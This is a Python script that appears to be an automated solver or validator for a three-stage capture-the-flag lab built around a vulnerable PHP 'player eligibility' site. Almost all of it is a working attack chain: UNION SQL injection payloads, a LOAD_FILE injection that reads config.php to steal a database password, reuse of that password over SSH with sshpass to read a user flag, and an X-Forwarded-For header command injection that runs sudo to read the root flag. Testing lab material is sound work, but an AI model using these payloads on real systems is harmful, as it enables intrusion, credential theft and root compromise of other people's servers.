#!/usr/bin/env python3
"""Independent network attacker for the three Union Challenges on one target."""
from __future__ import annotations
import http.cookiejar
import os
import re
import socket
import subprocess
import urllib.error
import urllib.parse
import urllib.request

HOST = os.environ.get("TARGET_HOST", "union-target")
TARGET_IP = socket.gethostbyname(HOST)
BASE = f"http://{TARGET_IP}"
EXPECTED_QUALIFIER = os.environ["EXPECTED_QUALIFIER"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
STAGE = os.environ.get("UNION_STAGE", "root")
if STAGE not in {"qualifier", "user", "root"}:
    raise SystemExit("UNION_STAGE must be qualifier, user or root")
COOKIES = http.cookiejar.CookieJar()
HTTP = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(COOKIES))


def request(path: str, fields: dict[str, str] | None = None, headers: dict[str, str] | None = None):
    data = urllib.parse.urlencode(fields).encode() if fields is not None else None
    req = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    if data is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with HTTP.open(req, timeout=15) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", "replace")


def ssh_open() -> bool:
    try:
        with socket.create_connection((TARGET_IP, 22), timeout=2) as sock:
            sock.settimeout(2)
            return sock.recv(64).startswith(b"SSH-2.0-")
    except OSError:
        return False


def main() -> None:
    status, home = request("/")
    if status != 200 or "Player Eligibility Check" not in home:
        raise RuntimeError("normal UHC eligibility page was not discovered")
    if "Join the UHC - November Qualifiers" not in home:
        raise RuntimeError("unexpected Union landing page")
    if ssh_open():
        raise RuntimeError("SSH must be blocked before the qualifier is submitted")
    print("PASS: HTTP reconnaissance and initial SSH firewall policy", flush=True)

    # Challenge 01: real UNION result from the one-column MariaDB flag table.
    payload = "missing-player' UNION SELECT one FROM flag-- -"
    status, result = request("/index.php", {"player": payload})
    match = re.search(r"UHC\{[a-f0-9]{32}\}", result)
    if status != 200 or not match:
        raise RuntimeError("real MariaDB UNION did not disclose the qualifier Flag")
    qualifier = match.group(0)
    if qualifier != EXPECTED_QUALIFIER:
        raise RuntimeError("database qualifier does not match the generated Challenge answer")
    print("PASS: Challenge 01 — genuine UNION SQLi returned the exact qualifier Flag", flush=True)
    if STAGE == "qualifier":
        print("PASS: UHC Qualifier completed from a fresh target instance", flush=True)
        return

    # Challenge 02: native MariaDB FILE privilege reads the real PHP config.
    file_payload = "missing-player' UNION SELECT LOAD_FILE('/var/www/html/config.php')-- -"
    status, source = request("/index.php", {"player": file_payload})
    password = re.search(r'\$password\s*=\s*"([A-Za-z0-9_-]{10,64})"', source)
    if status != 200 or not password or "$servername" not in source:
        raise RuntimeError("LOAD_FILE did not disclose the real application DB configuration")
    db_password = password.group(1)
    print("PASS: Challenge 02 — MariaDB LOAD_FILE disclosed the live application credential", flush=True)

    # The same qualifier unlocks the actual session-gated firewall route.
    status, admitted = request("/challenge.php", {"flag": qualifier})
    if status != 200 or "Welcome Back!" not in admitted or "Your IP Address has now been granted SSH Access." not in admitted:
        raise RuntimeError("valid qualifier did not create an authenticated session and open SSH")
    if not ssh_open():
        raise RuntimeError("the real iptables rule did not admit the attacker's source IP")
    print("PASS: valid qualifier opened SSH for the same network client", flush=True)

    ssh = subprocess.run(
        [
            "sshpass", "-p", db_password, "ssh",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=5",
            f"uhc@{TARGET_IP}", "id -un; cat /home/uhc/user.txt",
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=15,
        check=True,
    )
    if "uhc" not in ssh.stdout or EXPECTED_USER not in ssh.stdout:
        raise RuntimeError("SSH credential reuse did not return the exact User Flag")
    print("PASS: Challenge 02 — disclosed credential reused over real SSH for exact User Flag", flush=True)
    if STAGE == "user":
        print("PASS: Hidden Credentials completed from a fresh target instance", flush=True)
        return

    # Challenge 03: X-Forwarded-For is concatenated into the real system() command.
    # The authenticated PHP session is retained by the same HTTP cookie jar.
    injected = "127.0.0.1; sudo -n id; sudo -n cat /root/root.txt; #"
    status, root_page = request("/firewall.php", headers={"X-Forwarded-For": injected})
    if status != 200 or "Welcome Back!" not in root_page:
        raise RuntimeError("authenticated firewall route rejected the request")
    if "uid=0(root)" not in root_page or EXPECTED_ROOT not in root_page:
        raise RuntimeError("HTTP header command injection did not return the exact Root Flag as UID 0")
    print("PASS: Challenge 03 — real X-Forwarded-For command injection reached sudo UID 0 and exact Root Flag", flush=True)


if __name__ == "__main__":
    main()
